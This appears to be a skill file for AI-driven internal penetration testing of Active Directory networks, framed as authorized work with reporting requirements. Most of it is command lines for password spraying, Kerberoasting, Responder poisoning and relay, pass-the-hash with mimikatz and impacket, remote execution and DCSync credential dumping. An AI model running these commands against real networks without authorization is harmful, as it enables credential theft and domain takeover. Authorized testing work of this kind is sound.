---
name: internal-network
description: Internal network penetration testing including Active Directory assessment, lateral movement, privilege escalation, and network segmentation testing.
version: "1.0.0"
author: TYGR Security
tags:
  - internal
  - active-directory
  - lateral-movement
  - privilege-escalation
task_types:
  - internal
  - red-team
tools:
  - nmap
  - crackmapexec
  - impacket
  - bloodhound
  - responder
  - mimikatz
priority: 90
---

# Internal Network Penetration Testing Skill

## Overview
This skill provides methodology for internal network penetration testing, focusing on Active Directory environments, lateral movement, and privilege escalation.

## Phase 1: Network Discovery

### Host Discovery
```bash
# ARP scan for local subnet
nmap -sn -PR 192.168.1.0/24

# Ping sweep with multiple probes
nmap -sn -PE -PP -PS21,22,25,80,443,445,3389 10.0.0.0/8
```

### Service Enumeration
```bash
# Quick port scan
nmap -sS -sV --top-ports 1000 -oA quick_scan <target_range>

# Full port scan
nmap -sS -sV -p- -T4 -oA full_scan <target>
```

## Phase 2: Active Directory Enumeration

### Domain Information
```bash
# Enumerate domain controllers
nslookup -type=SRV _ldap._tcp.dc._msdcs.<domain>

# Get domain info via LDAP
ldapsearch -x -H ldap://<dc_ip> -b "DC=domain,DC=com"
```

### User and Group Enumeration
```bash
# Using crackmapexec
crackmapexec smb <dc_ip> -u '' -p '' --users
crackmapexec smb <dc_ip> -u '' -p '' --groups

# Using impacket
GetADUsers.py -all -dc-ip <dc_ip> <domain>/
```

### BloodHound Collection
```bash
# SharpHound collection
SharpHound.exe -c All --domain <domain>

# Python collector
bloodhound-python -u <user> -p <pass> -d <domain> -dc <dc_ip> -c all
```

## Phase 3: Credential Attacks

### Password Spraying
```bash
# Spray common passwords
crackmapexec smb <dc_ip> -u users.txt -p 'Winter2024!' --continue-on-success

# Using kerbrute
kerbrute passwordspray -d <domain> users.txt 'Winter2024!'
```

### Kerberoasting
```bash
# Request TGS tickets for service accounts
GetUserSPNs.py -request -dc-ip <dc_ip> <domain>/<user>:<password>

# Crack tickets
hashcat -m 13100 kerberoast.txt wordlist.txt
```

### AS-REP Roasting
```bash
# Find accounts without pre-auth
GetNPUsers.py -dc-ip <dc_ip> <domain>/ -usersfile users.txt -format hashcat
```

### LLMNR/NBT-NS Poisoning
```bash
# Capture hashes with Responder
responder -I eth0 -wrf

# Relay attacks
ntlmrelayx.py -tf targets.txt -smb2support
```

## Phase 4: Lateral Movement

### Pass-the-Hash
```bash
# Using crackmapexec
crackmapexec smb <target> -u <user> -H <ntlm_hash>

# Using impacket
psexec.py -hashes :<ntlm_hash> <domain>/<user>@<target>
wmiexec.py -hashes :<ntlm_hash> <domain>/<user>@<target>
```

### Pass-the-Ticket
```bash
# Export tickets
mimikatz # sekurlsa::tickets /export

# Import and use
export KRB5CCNAME=<ticket.ccache>
psexec.py -k -no-pass <domain>/<user>@<target>
```

### Remote Code Execution
```bash
# WMI execution
wmiexec.py <domain>/<user>:<password>@<target>

# SMB execution
psexec.py <domain>/<user>:<password>@<target>

# WinRM
evil-winrm -i <target> -u <user> -p <password>
```

## Phase 5: Privilege Escalation

### Local Privilege Escalation
Check for:
- Unquoted service paths
- Weak service permissions
- AlwaysInstallElevated
- Stored credentials
- DLL hijacking

### Domain Privilege Escalation
Look for:
- Kerberos delegation (unconstrained/constrained)
- GPO abuse
- ACLDCL misconfigurations
- Certificate template abuse

### DCSync Attack
```bash
# Extract all domain hashes
secretsdump.py <domain>/<admin>:<password>@<dc_ip>
```

## Phase 6: Persistence (if authorized)

Document but do not implement without explicit authorization:
- Golden Ticket
- Silver Ticket
- Skeleton Key
- AdminSDHolder modification

## Network Segmentation Testing
- Test firewall rules between segments
- Verify VLAN isolation
- Check for routing misconfigurations

## Reporting Requirements
For each finding:
- Attack path visualization
- Affected systems
- Risk to business
- Remediation priority
- Technical remediation steps
